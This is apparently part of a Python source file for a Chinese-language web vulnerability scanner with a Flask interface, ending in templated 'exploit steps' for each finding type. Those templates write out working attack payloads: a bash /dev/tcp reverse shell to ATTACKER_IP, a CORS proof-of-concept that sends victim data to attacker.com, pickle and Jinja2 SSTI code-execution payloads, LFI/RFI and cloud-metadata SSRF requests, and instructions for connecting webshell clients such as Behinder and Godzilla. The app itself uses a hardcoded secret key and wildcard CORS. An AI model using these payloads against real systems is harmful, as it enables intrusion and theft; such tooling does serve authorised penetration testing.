     $ python3 -c "import pickle,os;pickle.dumps(__import__('os').system('id'))" > p.pkl

     $ curl -X POST "{url}" --data-binary @p.pkl



  5. 【验证命令执行】

     $ nc -lvnp 4444  # 攻击者监听

     → 发送反向shell payload

     → 获取交互式shell



修复建议:

  ✓ 避免直接反序列化用户输入

  ✓ 使用白名单机制限制可反序列化的类

  ✓ Java: 升级JDK, 启用SerializationFilter

  ✓ Python: 禁用pickle, 使用JSON替代

  ✓ 监控异常反序列化行为

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── 命令注入 ─────

            elif "命令注入" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - Burp Suite (抓包测试)

  - commix (自动命令注入工具)

  - curl

  - nc (netcat, 用于反向shell)



复现步骤:

  1. 【识别注入点】

     $ curl "{url}?{param}=127.0.0.1"

     → 观察响应,确认参数被传递给系统命令



  2. 【基础命令注入测试】

     $ curl "{url}?{param}=127.0.0.1;id"

     $ curl "{url}?{param}=127.0.0.1|id"

     $ curl "{url}?{param}=127.0.0.1%26%26id"

     → 检查响应中是否包含uid/gid等命令输出



  3. 【时间盲注检测】

     $ curl "{url}?{param}=127.0.0.1;sleep+5"

     → 测量响应时间,基准+5秒则存在注入



  4. 【自动利用(commix)】

     $ python3 commix.py --url="{url}?{param}=127.0.0.1"

     → 自动检测并利用命令注入



  5. 【获取反向shell】

     $ nc -lvnp 4444  # 攻击者监听

     $ curl "{url}?{param}=127.0.0.1;bash+-i+>%26/dev/tcp/ATTACKER_IP/4444+0>%261"

     → 获取交互式shell



修复建议:

  ✓ 避免使用system()/exec()等执行用户输入

  ✓ 使用参数化API: subprocess.run(['cmd', arg], shell=False)

  ✓ 严格输入校验(白名单)

  ✓ 使用sudo限制权限

  ✓ WAF规则拦截命令注入特征

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── CORS滥用 ─────

            elif "CORS" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - 浏览器开发者工具

  - Burp Suite

  - CORS Exploit PoC页面



复现步骤:

  1. 【检测CORS配置】

     $ curl -v -H "Origin: https://evil.com" "{url}"

     → 检查响应头 Access-Control-Allow-Origin (ACAO)

     → 检查响应头 Access-Control-Allow-Credentials (ACAC)



  2. 【验证Origin反射】

     $ curl -v -H "Origin: https://attacker.example.com" "{url}"

     → 如果ACAO反射任意Origin,则存在漏洞



  3. 【构造PoC页面】

     创建evil.html:

     <script>

     fetch('{url}', {{credentials:'include'}})

       .then(r=>r.text())

       .then(d=>fetch('https://attacker.com/log?data='+btoa(d)));

     </script>

     → 诱使受害者访问evil.html

     → 受害者的Cookie会被自动携带,数据被外带



  4. 【null Origin绕过】

     $ curl -v -H "Origin: null" "{url}"

     → 部分应用允许null Origin(可通过iframe sandbox绕过)

     <iframe sandbox="allow-scripts allow-top-navigation allow-forms" src="javascript:fetch...">



修复建议:

  ✓ 使用严格的Origin白名单

  ✓ 不要使用通配符* 配合 Credentials:true

  ✓ 不要反射任意Origin

  ✓ 敏感接口验证Origin并使用CSRF Token

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── 开放重定向 ─────

            elif "开放重定向" in vtype or "redirect" in vtype.lower():

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - 浏览器

  - curl

  - Burp Suite



复现步骤:

  1. 【识别重定向参数】

     $ curl -v "{url}?{param}=https://evil.com"

     → 检查Location头是否包含恶意URL



  2. 【验证未验证重定向】

     $ curl -v -L "{url}?{param}=https://attacker.com"

     → 检查是否被重定向到attacker.com



  3. 【钓鱼利用】

     构造钓鱼URL:

     https://trusted-site.com{url}?{param}=https://evil-phishing.com

     → 诱使受害者点击

     → 受害者会先访问可信站点再被重定向到钓鱼站点



  4. 【绕过技巧】

     → 协议相对路径: //evil.com

     → 子域名绕过: evil.trusted-site.com

     → @符号绕过: trusted-site.com@evil.com

     → 双斜杠: ////evil.com



  5. 【SSRF组合利用】

     $ curl "{url}?{param}=http://169.254.169.254/latest/meta-data/"

     → 利用重定向进行SSRF攻击内网



修复建议:

  ✓ 使用白名单验证重定向目标

  ✓ 禁止重定向到外部域名

  ✓ 使用相对路径重定向

  ✓ 添加CSRF Token防止恶意请求

  ✓ 提示用户即将跳转到外部站点

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── 代码审计 ─────

            elif "代码审计" in vtype and "PHP" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

代码审计工具:

  - RIPS (PHP静态代码分析)
  - phpcs-security-audit
  - Semgrep (多语言代码审计)
  - SonarQube (代码质量与安全)
  - VS Code + 安全审计插件



PHP代码审计复现步骤:

  1. 【获取源码】

     → 从备份文件泄露获取: {url}

     → 或通过Git/SVN泄露还原代码

     $ git-dumper http://{url}/.git/ ./extracted

     → 提取后查看源代码



  2. 【SQL注入审计】

     → 搜索危险模式:
     $ grep -rn "mysql_query\|mysqli_query\|->query(" *.php
     $ grep -rn '\$_GET.*\.' *.php
     $ grep -rn '\$_POST.*\.' *.php

     → 确认用户输入直接拼接到SQL:
     $sql = "SELECT * FROM users WHERE id = " . $_GET['id'];
     → 可直接利用: /page?id=1' AND SLEEP(5)--



  3. 【XSS审计】

     → 搜索直接输出用户输入的位置:
     $ grep -rn "echo.*\$_" *.php
     $ grep -rn "print.*\$_" *.php

     → 反射型XSS利用:
     /page?msg=<script>alert(document.cookie)</script>



  4. 【命令注入审计】

     → 搜索危险函数:
     $ grep -rn "system\|exec\|shell_exec\|passthru\|eval\|assert" *.php

     → 利用方式:
     /cmd?cmd=;id;
     /cmd?cmd=|cat /etc/passwd



  5. 【文件包含审计】

     → 搜索include/require使用用户输入:
     $ grep -rn "include.*\$_\|require.*\$_" *.php

     → 本地文件包含(LFI):
     /page?file=../../../../etc/passwd
     → 远程文件包含(RFI):
     /page?file=http://attacker.com/shell.txt



修复建议:

  ✓ 使用参数化查询/预编译语句(PDO)
  ✓ 输出时进行HTML实体编码(htmlspecialchars)
  ✓ 禁用危险函数(disable_functions)
  ✓ 文件包含使用白名单
  ✓ 密码/密钥不硬编码,使用环境变量
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            elif "代码审计" in vtype and "JS" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

代码审计工具:

  - Semgrep (JS/TS静态分析)
  - ESLint + security 插件
  - njsscan (Node.js安全扫描)
  - Retire.js (检测有漏洞的JS库版本)
  - Burp Suite (JS文件分析)



JavaScript代码审计复现步骤:

  1. 【获取JS文件】

     → 从目标网站收集所有JS文件
     $ katana -u {url} -jc -output js_urls.txt
     → 下载JS文件到本地
     $ wget -i js_urls.txt -P ./js_files/



  2. 【敏感信息扫描】

     → 扫描API密钥和硬编码凭证:
     $ grep -rn "api_key\|secret_key\|password\|token" *.js
     $ grep -E "AKIA[0-9A-Z]{16}" *.js       # AWS Key
     $ grep -E "AIza[0-9A-Za-z\-_]{35}" *.js  # Google Key
     $ grep -E "sk-[A-Za-z0-9]{20,}" *.js    # OpenAI Key

     → 检测到的密钥可直接用于:
       - API服务越权访问
       - 云服务资源滥用
       - 数据泄露



  3. 【DOM XSS审计】

     → 搜索危险的DOM操作:
     $ grep -rn "innerHTML\|outerHTML\|document.write" *.js
     $ grep -rn "eval\|new Function\|setTimeout.*\"" *.js

     → 确认污染源(sink):
       污染源: location.hash / location.search / URLSearchParams
       汇入点: innerHTML / document.write / eval

     → 利用示例(hash注入):
     /page#<img src=x onerror=alert(1)>



  4. 【原型污染审计】

     → 搜索不安全的对象合并:
     $ grep -rn "Object.assign\|_.merge\|deepmerge" *.js
     $ grep -rn "__proto__\|constructor.prototype" *.js

     → 原型污染利用:
     /?__proto__.isAdmin=true
     /?constructor.prototype.isAdmin=true



  5. 【API端点发现】

     → 从JS中提取API路径:
     $ grep -Eo '["\x27]/[a-zA-Z0-9_/-]{3,}["\x27]' *.js | sort -u
     → 发现隐藏的API端点进行进一步测试



修复建议:

  ✓ 不在前端代码中硬编码密钥/密码
  ✓ 使用Content Security Policy防止XSS
  ✓ 避免使用eval/innerHTML等危险操作
  ✓ 前端代码构建时混淆敏感信息
  ✓ 使用环境变量管理密钥
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            elif "代码审计" in vtype and "Python" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

代码审计工具:

  - Semgrep (Python静态分析)
  - Bandit (Python安全审计)
  - Pycharm + Security 插件
  - SonarQube (代码质量与安全)
  - pip-audit (检测依赖漏洞)



Python代码审计复现步骤:

  1. 【获取源码】

     → 从备份/泄露获取Python代码
     → 或通过Git泄露还原:
     $ git-dumper http://{url}/.git/ ./extracted
     → 提取后查看源代码结构



  2. 【SQL注入审计】

     → 搜索字符串格式化SQL:
     $ grep -rn "execute.*f\"\|execute.*%(" *.py
     $ grep -rn "\.execute(.*\.format(" *.py

     → 危险模式:
     cursor.execute(f"SELECT * FROM users WHERE id = {{user_id}}")
     cursor.execute("SELECT * FROM users WHERE id = %s" % user_input)

     → 正确方式(参数化查询):
     cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))



  3. 【命令注入审计】

     → 搜索危险函数:
     $ grep -rn "os.system\|subprocess" *.py
     $ grep -rn "eval(\|exec(" *.py

     → 命令注入利用:
     /cmd?cmd=;id;
     /cmd?cmd=|cat /etc/passwd



  4. 【SSTI模板注入审计】

     → 搜索模板渲染函数:
     $ grep -rn "render_template_string\|Template(" *.py

     → SSTI利用(Jinja2):
     /?name={{7*7}}
     /?name={{config.items()}}
     /?name={{config.__class__.__init__.__globals__['os'].popen('id').read()}}



  5. 【反序列化审计】

     → 搜索pickle使用:
     $ grep -rn "pickle.loads\|pickle.load" *.py

     → Pickle反序列化RCE利用:
     → 构造恶意pickle payload
     → 通过POST/Cookie发送给应用
     → 触发任意代码执行



修复建议:

  ✓ 使用参数化查询,禁止字符串拼接SQL
  ✓ 禁止使用pickle处理用户输入,使用JSON
  ✓ render_template_string不接收用户输入
  ✓ subprocess设置shell=False,使用参数列表
  ✓ 依赖库定期审计(pip-audit)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Webshell - 冰蝎/菜刀/蚁剑/哥斯拉 ─────

            elif "Webshell" in vtype or "web" in vtype.lower() and "shell" in vtype.lower():

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Webshell检测与利用工具:

  - 中国菜刀 (China Chopper)
  - 蚁剑 (AntSword) - 开源跨平台Webshell管理
  - 冰蝎 (Behinder) - 加密流量Webshell
  - 哥斯拉 (Godzilla) - 全平台内存马
  - Weevely3 - PHP隐形后门
  - 刀客 (Cknife)

  静态分析工具:
  - D盾 (D-Scan) - Webshell查杀
  - 河马WebShell查杀
  - Shell Detector
  - find + grep 手工查找



Webshell验证与利用步骤:

  1. 【确认Webshell存在】

     $ curl "{url}"
     → 观察响应内容,检测特征码
     → 冰蝎: 响应包含md5/eval/assert等关键字
     → 菜刀: 响应短小(一句话木马)



  2. 【冰蝎连接利用】

     → 下载冰蝎客户端: https://github.com/rebeyond/Behinder
     → 打开冰蝎, 添加服务器:
       URL: {url}
       密码: pass (默认, 可能被修改)
       类型: PHP/JSP/ASPX

     → 连接成功后可执行:
       - 命令执行
       - 文件管理(上传/下载/编辑)
       - 数据库管理
       - 反弹Shell
       - 内网代理(Socks)



  3. 【菜刀/蚁剑连接利用】

     → 打开中国菜刀或蚁剑
     → 添加Webshell:
       URL: {url}
       密码: x (一句话密码, 需确认)
       类型: PHP/ASP/JSP/ASPX/Custom

     → 连接后功能:
       - 文件管理
       - 虚拟终端
       - 数据库管理
       - 代码执行



  4. 【哥斯拉利用】

     → 下载哥斯拉客户端
     → 生成对应类型的Webshell
     → 上传到目标服务器
     → 客户端连接, 功能包括:
       - 命令执行 / 文件管理
       - 数据库管理 / 屏幕截图
       - 内存马注入 (Tomcat/Jetty/Resin)
       - 绕过WAF/杀软的加密通信



  5. 【手工验证一句话木马】

     → 菜刀型验证:
     $ curl -X POST "{url}" -d "x=phpinfo();"
     → 替换x为实际连接密码

     → 冰蝎型验证 (加密流量):
     → 必须使用冰蝎客户端连接验证

     → 反弹shell:
     $ nc -lvnp 4444  # 攻击者监听
     → 通过webshell执行反弹命令



修复与清理建议:

  ✓ 立即删除被植入的Webshell文件
  ✓ 检查所有上传目录 /uploads /tmp /cache
  ✓ 审计Web服务器访问日志找上传来源
  ✓ 排查所有代码文件, 搜索: eval/assert/system/exec/cmd
  ✓ $ grep -rn "eval\\|assert\\|system\\|shell_exec" . --include="*.php"
  ✓ 检查 .htaccess 是否被篡改
  ✓ 加固上传功能, 限制文件类型和路径
  ✓ WAF增加Webshell特征拦截规则
  ✓ 禁用危险函数: disable_functions
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── 通用 ─────

            else:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - 浏览器

  - curl

  - Burp Suite



复现步骤:

  1. 【访问目标】

     → 在浏览器中访问: {url}



  2. 【curl查看】

     $ curl -v "{url}"



  3. 【抓包分析】

     → 使用Burp Suite进行抓包分析



  4. 【手动验证】

     → 根据漏洞类型进行相应测试



修复建议:

  ✓ 根据具体漏洞类型采取对应修复措施

  ✓ 参考相关CVE修复方案

  ✓ 进行代码审计确认根本原因

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            steps.append(step)



        self.results["exploit_steps"] = steps

        return steps





    def run_full_scan(self):

        self._log("="*50)

        self._log(f"开始扫描目标: {self.domain} (深度模式: {self.deep_mode})")

        self._log("="*50)



        steps = [

            ("IP解析", self.resolve_ip),

            ("DNS记录查询", self.get_dns_records),

            ("WHOIS查询", self.get_whois),

            ("子域名枚举", self.enumerate_subdomains),

            ("端口扫描", self.scan_ports),

        ]



        for name, fn in steps:

            if self.is_stopped():

                self._stopped = True

                self._log(f"用户中止扫描，已在【{name}】阶段停止", "WARN")

                break

            try:

                fn()

            except Exception as e:

                self._log(f"{name}阶段异常: {e}", "ERROR")



        if self._stopped:

            self.results["stopped"] = True

            return self.results



        try:

            self.fetch_http_info()

        except Exception as e:

            self._log(f"HTTP信息获取异常: {e}", "ERROR")



        if self.is_stopped():

            self._stopped = True

            self._log("用户中止扫描，已在【HTTP信息获取】后停止", "WARN")

            self.results["stopped"] = True

            return self.results



        http_info = self.results.get("http_info", {})

        has_http = len(http_info) > 0



        if not has_http:

            self._log("未获取到HTTP信息，跳过WAF检测和漏洞扫描", "WARN")

            self._log("请检查目标网站是否可访问", "WARN")

        else:

            http_steps = [

                ("WAF检测", self.detect_waf),

                ("轻量漏洞扫描", self.light_vuln_scan),

                ("SSRF探测", self.ssrf_scan),

                ("CSRF探测", self.csrf_scan),

                ("文件上传探测", self.file_upload_scan),

                ("逻辑漏洞探测", self.logic_vuln_scan),

                ("JWT弱点探测", self.jwt_scan),

                ("API安全测试", self.api_security_scan),

                ("Python漏洞探测", self.python_vuln_scan),

                ("Java漏洞探测", self.java_vuln_scan),

                ("C/C++漏洞探测", self.c_vuln_scan),

                ("XXE漏洞探测", self.xxe_scan),

                ("反序列化漏洞探测", self.deserialize_scan),

                ("命令注入探测", self.command_injection_scan),

                ("CORS滥用探测", self.cors_abuse_scan),

                ("开放重定向探测", self.open_redirect_scan),
                ("代码审计", self.code_audit_scan),
                ("Webshell检测", self.webshell_detect),

            ]

            for name, fn in http_steps:

                if self.is_stopped():

                    self._stopped = True

                    self._log(f"用户中止扫描，已在【{name}】阶段停止", "WARN")

                    break

                try:

                    fn()

                except Exception as e:

                    self._log(f"{name}阶段异常: {e}", "ERROR")



        if self._stopped:

            self.results["stopped"] = True

            return self.results



        if self.deep_mode:

            if self.is_stopped():

                self._stopped = True

                self._log("用户中止扫描，已在【深度扫描】前停止", "WARN")

            elif not has_http:

                self._log("未获取到HTTP信息，跳过深度扫描", "WARN")

            else:

                try:

                    self.deep_scan()

                except Exception as e:

                    self._log(f"深度扫描异常: {e}", "ERROR")



        if not self._stopped:

            self.generate_exploit_steps()

            self._save_results_to_file()

            self._log("扫描完成！结果已保存到 reports/ 目录")

        return self.results



    def _save_results_to_file(self):

        """将扫描结果保存到JSON文件"""

        import os

        from datetime import datetime



        reports_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "reports")

        os.makedirs(reports_dir, exist_ok=True)



        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")

        filename = f"scan_{self.domain}_{timestamp}.json"

        filepath = os.path.join(reports_dir, filename)



        report_data = {

            "scan_time": datetime.now().isoformat(),

            "domain": self.domain,

            "deep_mode": self.deep_mode,

            "results": self.results

        }



        try:

            with open(filepath, 'w', encoding='utf-8') as f:

                json.dump(report_data, f, ensure_ascii=False, indent=2)

            self._log(f"扫描报告已保存: {filename}")

        except Exception as e:

            self._log(f"保存报告失败: {e}", "ERROR")





# ---------- Flask Web 应用 ----------

app = Flask(__name__, static_folder='static', static_url_path='/static')

app.config['SECRET_KEY'] = 'super-secret-key'



# ---------- CORS 支持（允许独立HTML跨域访问API） ----------

@app.after_request

def add_cors_headers(response):

    response.headers['Access-Control-Allow-Origin'] = '*'

    response.headers['Access-Control-Allow-Methods'] = 'GET, POST, OPTIONS'

    response.headers['Access-Control-Allow-Headers'] = 'Content-Type, Authorization'

    response.headers['Access-Control-Max-Age'] = '3600'

    return response


@app.route('/<path:path>', methods=['OPTIONS'])
def handle_options(path):
    """全局OPTIONS处理，确保预检请求返回完整CORS头"""
    resp = jsonify({})
    resp.headers['Access-Control-Allow-Origin'] = '*'
    resp.headers['Access-Control-Allow-Methods'] = 'GET, POST, OPTIONS'
    resp.headers['Access-Control-Allow-Headers'] = 'Content-Type, Authorization'
    resp.headers['Access-Control-Max-Age'] = '3600'
    return resp



# 存储扫描任务状态

scan_tasks = {}



class ScanTask:

    def __init__(self, domain, deep_mode):

        self.domain = domain

        self.deep_mode = deep_mode

        self.status = "pending"  # pending, running, finished, error, stopped

        self.logs = []

        self.result = None

        self.error = None

        self.start_time = None

        self.end_time = None

        self.stop_event = threading.Event()



    def request_stop(self):

        """由 /stop_scan 接口调用，请求停止当前任务"""

        self.stop_event.set()

        self.add_log("收到停止请求，正在中止...")



    def add_log(self, msg):

        self.logs.append({"time": time.strftime("%H:%M:%S"), "msg": msg})

        # 限制日志数量

        if len(self.logs) > 200:

            self.logs = self.logs[-200:]



    def run(self):

        self.status = "running"

        self.start_time = time.time()

        try:

            scanner = AdvancedDomainScanner(

                self.domain, self.deep_mode,

                log_callback=self.add_log,

                stop_event=self.stop_event

            )

            self.result = scanner.run_full_scan()

            if self.stop_event.is_set():

                self.status = "stopped"

            else:

                self.status = "finished"

        except Exception as e:

            if self.stop_event.is_set():

                self.status = "stopped"

            else:

                self.status = "error"

                self.error = str(e)

                self.add_log(f"扫描异常: {e}")

        self.end_time = time.time()



def start_scan_task(domain, deep_mode):

    task_id = f"{domain}_{int(time.time())}"

    task = ScanTask(domain, deep_mode)

    scan_tasks[task_id] = task

    thread = threading.Thread(target=task.run)

    thread.daemon = True

    thread.start()

    return task_id



@app.route('/')

def index():

    return render_template_string(HTML_TEMPLATE)



@app.route('/start_scan', methods=['POST', 'OPTIONS'])

def start_scan():

    if request.method == 'OPTIONS':

        return jsonify({}), 200

    data = request.get_json()

    domain = data.get('domain', '').strip()

    deep_mode = data.get('deep_mode', False)

    if not domain:

        return jsonify({"error": "请输入域名"}), 400

    # 移除协议

    if domain.startswith(('http://', 'https://')):

        domain = urlparse(domain).netloc or domain.split('//')[1].split('/')[0]

    task_id = start_scan_task(domain, deep_mode)

    return jsonify({"task_id": task_id})



@app.route('/stop_scan', methods=['POST', 'OPTIONS'])

def stop_scan():

    """停止指定任务，支持无 task_id 时停止当前任务"""

    if request.method == 'OPTIONS':

        return jsonify({}), 200

    data = request.get_json(silent=True) or {}

    task_id = data.get('task_id', '').strip()



    if not task_id:

        # 找到当前正在运行的任务

        running = [tid for tid, t in scan_tasks.items() if t.status == "running"]

        if not running:

            return jsonify({"error": "没有正在运行的任务"}), 404

        task_id = running[0]



    task = scan_tasks.get(task_id)

    if not task:

        return jsonify({"error": "任务不存在"}), 404

    if task.status != "running":

        return jsonify({"error": f"任务状态为 {task.status}，无法停止", "task_id": task_id, "status": task.status}), 400



    task.request_stop()

    return jsonify({"success": True, "task_id": task_id, "message": "已发送停止信号"})



@app.route('/health')

def health_check():

    return jsonify({"success": True, "message": "服务器连接正常", "service": "灴螃蟹漏洞扫描器 v2.0"})



@app.route('/status/<task_id>')

def status(task_id):

    task = scan_tasks.get(task_id)

    if not task:

        return jsonify({"error": "任务不存在"}), 404

    return jsonify({

        "status": task.status,

        "logs": task.logs,

        "result": task.result,

        "error": task.error,

        "start_time": task.start_time,

        "end_time": task.end_time

    })



# ---------- 炫酷前端 HTML（从外部文件加载） ----------

def load_html_template():

    """优先从外部文件加载HTML，回退到内置模板"""

    import os, sys

    candidates = []

    meipass = getattr(sys, '_MEIPASS', None)

    if meipass:

        candidates.append(os.path.join(meipass, 'frontend', '灴螃蟹.html'))

    candidates.append(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'frontend', '灴螃蟹.html'))

    for path in candidates:

        if os.path.isfile(path):

            with open(path, 'r', encoding='utf-8') as f:

                return f.read()

    return '<html><body><h1>灴螃蟹</h1><p>frontend/灴螃蟹.html not found</p></body></html>'



HTML_TEMPLATE = load_html_template()



# ---------- 启动 Flask ----------

if __name__ == '__main__':

    import io

    # 无控制台模式(stdout为None)时重定向到虚拟流，避免print崩溃

    if sys.stdout is None:

        sys.stdout = io.StringIO()

    if sys.stderr is None:

        sys.stderr = io.StringIO()

    

    if Flask is None or requests is None:

        print("错误：缺少必要的依赖模块（Flask 或 requests），请先安装依赖：")

        print("pip install flask requests python-whois dnspython")

        sys.exit(1)

    

    import webbrowser

    SERVER_PORT = 5000

    SERVER_URL = f"http://127.0.0.1:{SERVER_PORT}"

    

    def open_browser_when_ready():

        """通过健康检查确认Flask完全就绪后再打开浏览器(永久修复Failed to fetch)"""

        import urllib.request

        max_retries = 30  # 最多等待30次(约15秒)

        for i in range(max_retries):

            try:

                req = urllib.request.urlopen(f"{SERVER_URL}/health", timeout=1)

                if req.status == 200:

                    # 服务真正就绪,再等0.5秒确保稳定

                    time.sleep(0.5)

                    webbrowser.open(SERVER_URL)

                    return

            except Exception:

                pass

            time.sleep(0.5)

        # 超时后仍然尝试打开(最后一次)

        try:

            webbrowser.open(SERVER_URL)

        except Exception:

            pass

    

    # 在后台线程中打开浏览器(等待服务就绪)

    browser_thread = threading.Thread(target=open_browser_when_ready)

    browser_thread.daemon = True

    browser_thread.start()

    

    print(f"""

    ==================================================

      Web漏洞扫描框架 v3.0

      访问: {SERVER_URL}

      浏览器将在服务就绪后自动打开...

      仅限授权安全测试使用

    ==================================================

    """)

    app.run(host='0.0.0.0', port=SERVER_PORT, debug=False, threaded=True)